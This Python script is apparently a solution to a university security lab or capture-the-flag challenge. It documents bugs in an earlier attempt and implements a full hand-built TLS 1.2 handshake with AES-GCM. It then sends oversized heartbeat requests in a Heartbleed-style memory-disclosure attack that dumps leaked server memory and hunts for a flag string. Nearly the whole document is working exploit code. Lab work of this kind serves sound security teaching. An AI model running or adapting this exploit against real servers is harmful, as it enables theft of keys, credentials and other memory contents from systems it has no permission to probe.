#!/usr/bin/env python3
"""
Corrected Heartbleed extraction for the "My heart only bleeds for you" lab.

Bugs in the original heartbeat.py
---------------------------------
1. It ALWAYS appends 16 bytes of padding.  The server echoes our message first,
   so that padding (plus the 1-byte payload "x") hides buffer bytes 11..43.  With
   no payload/padding we start leaking server memory immediately after the
   3-byte heartbeat header.
2. Its leak test `len(pt) > len(payload)+16` is always true, and its claimed-length
   sweep goes to 0x7f.  The server builds the response in a fixed ~87-byte buffer
   and RESETS the connection for ANY claimed length above 0x54 (84).  So it is
   pointless (and connection-killing) to go higher: 0x54 is the real ceiling.

Server behaviour observed
-------------------------
* TLS 1.2, RSA kex, AES-128-GCM (0x009c).  Record buffer layout:
      [8-byte GCM explicit nonce][plaintext][16-byte GCM tag]
* Heartbeat handler copies `claimed` bytes from `plaintext + 3` (buffer offset 11)
  without checking that they exist.  For a minimal 3-byte heartbeat message the
  copy therefore returns, in the response payload:
      [ our request's GCM tag (16 bytes) ][ stale server memory (68 bytes) ]
  then 16 bytes of server-side padding.
* claimed > 0x54 resets the connection (fixed response buffer), so the reachable
  memory window is at most buffer offsets 27..94.

Run:
    python3 solve_fixed.py [host] [port] [sni]
"""
import socket, struct, sys, os, re, hmac, hashlib
from cryptography import x509
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

HOST = sys.argv[1] if len(sys.argv) > 1 else "cns-test.idlab.uantwerpen.be"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 50021
SNI  = sys.argv[3] if len(sys.argv) > 3 else "legacy.cns.local"
VER = b"\x03\x03"
MAX_CLAIM = 0x54
FLAG = re.compile(rb"cns\{[^}]*\}")


def u16(n): return struct.pack(">H", n)
def u24(n): return struct.pack(">I", n)[1:]
def P(secret, seed, n):
    out, A = b"", seed
    while len(out) < n:
        A = hmac.new(secret, A, hashlib.sha256).digest()
        out += hmac.new(secret, A + seed, hashlib.sha256).digest()
    return out[:n]
def prf(secret, label, seed, n): return P(secret, label + seed, n)


def client_hello(cr):
    sni = SNI.encode()
    name = b"\x00" + u16(len(sni)) + sni
    ext = (b"\x00\x00" + u16(len(name) + 2) + u16(len(name)) + name +
           b"\x00\x0d" + u16(18) + u16(16) + bytes.fromhex("04010501060104030503060302010203") +
           b"\x00\x0f\x00\x01\x01")
    ciphers = bytes.fromhex("009c00ff")
    body = VER + cr + b"\x00" + u16(len(ciphers)) + ciphers + b"\x01\x00" + u16(len(ext)) + ext
    return b"\x01" + u24(len(body)) + body


def seal(key, fixed, seq, ctype, pt):
    ex = struct.pack(">Q", seq)
    return ex + AESGCM(key).encrypt(fixed + ex, pt, ex + bytes([ctype]) + VER + u16(len(pt)))
def opn(key, fixed, seq, ctype, payload):
    ex, ct = payload[:8], payload[8:]
    return AESGCM(key).decrypt(fixed + ex, ct, struct.pack(">Q", seq) + bytes([ctype]) + VER + u16(len(ct) - 16))


def recv_record(s):
    hdr = b""
    while len(hdr) < 5:
        c = s.recv(5 - len(hdr))
        if not c:
            return None, None
        hdr += c
    n = int.from_bytes(hdr[3:5], "big")
    d = b""
    while len(d) < n:
        c = s.recv(n - len(d))
        if not c:
            break
        d += c
    return hdr[0], d


def handshake():
    s = socket.create_connection((HOST, PORT), timeout=10)
    s.settimeout(10)
    cr = os.urandom(32)
    ch = client_hello(cr)
    s.sendall(b"\x16\x03\x01" + u16(len(ch)) + ch)
    tr = ch
    sr = cert = None
    buf = b""
    done = False
    while not done:
        t, d = recv_record(s)
        if t != 22:
            if t is None or t == 21:
                raise RuntimeError("handshake failed")
            continue
        buf += d
        while len(buf) >= 4:
            ml = int.from_bytes(buf[1:4], "big")
            if len(buf) < 4 + ml:
                break
            m = buf[:4 + ml]
            buf = buf[4 + ml:]
            tr += m
            if m[0] == 2:  sr = m[6:38]
            if m[0] == 11: cl = int.from_bytes(m[7:10], "big"); cert = m[10:10 + cl]
            if m[0] == 14: done = True
    pub = x509.load_der_x509_certificate(cert).public_key()
    pm = b"\x03\x03" + os.urandom(46)
    enc = pub.encrypt(pm, padding.PKCS1v15())
    cke = b"\x10" + u24(len(enc) + 2) + u16(len(enc)) + enc
    s.sendall(b"\x16\x03\x03" + u16(len(cke)) + cke)
    tr += cke
    master = prf(pm, b"master secret", cr + sr, 48)
    kb = prf(master, b"key expansion", sr + cr, 40)
    cwk, swk, cfi, sfi = kb[:16], kb[16:32], kb[32:36], kb[36:40]
    s.sendall(b"\x14\x03\x03\x00\x01\x01")
    fin = b"\x14" + u24(12) + prf(master, b"client finished", hashlib.sha256(tr).digest(), 12)
    rec = seal(cwk, cfi, 0, 22, fin)
    s.sendall(b"\x16\x03\x03" + u16(len(rec)) + rec)
    while True:
        t, d = recv_record(s)
        if t == 20: continue
        if t == 22: break
        raise RuntimeError("no server Finished")
    return s, cwk, swk, cfi, sfi


def beat_once(claimed):
    """One heartbeat, no payload, no padding -> maximum clean leak."""
    try:
        s, cwk, swk, cfi, sfi = handshake()
        hb = b"\x01" + u16(claimed)                      # 3-byte message, no padding
        rec = seal(cwk, cfi, 1, 24, hb)
        s.sendall(b"\x18\x03\x03" + u16(len(rec)) + rec)
        t, d = recv_record(s)
        s.close()
        if t != 24:
            return None
        return opn(swk, sfi, 1, 24, d)
    except Exception:
        return None


def hx(b, n=400):
    out = []
    for i in range(0, min(len(b), n), 16):
        c = b[i:i + 16]
        out.append("  %04x  " % i + " ".join("%02x" % x for x in c).ljust(47) +
                   "  " + "".join(chr(x) if 32 <= x < 127 else '.' for x in c))
    return "\n".join(out)


def main():
    best = b""
    for claimed in range(MAX_CLAIM, 0, -1):
        pt = beat_once(claimed)
        if pt is None:
            continue
        if FLAG.search(pt):
            print("FLAG:", FLAG.search(pt).group().decode())
            print(hx(pt))
            return
        body = pt[3:]
        leak = body[16:] if len(body) > 16 else b""   # drop the echoed request tag
        if len(leak) > len(best):
            best = leak
    print("[*] leaked server memory (body[16:], %d bytes):" % len(best))
    print(hx(best))
    print("[*] no cns{...} found in the reachable window (server caps at 0x54).")


if __name__ == "__main__":
    main()
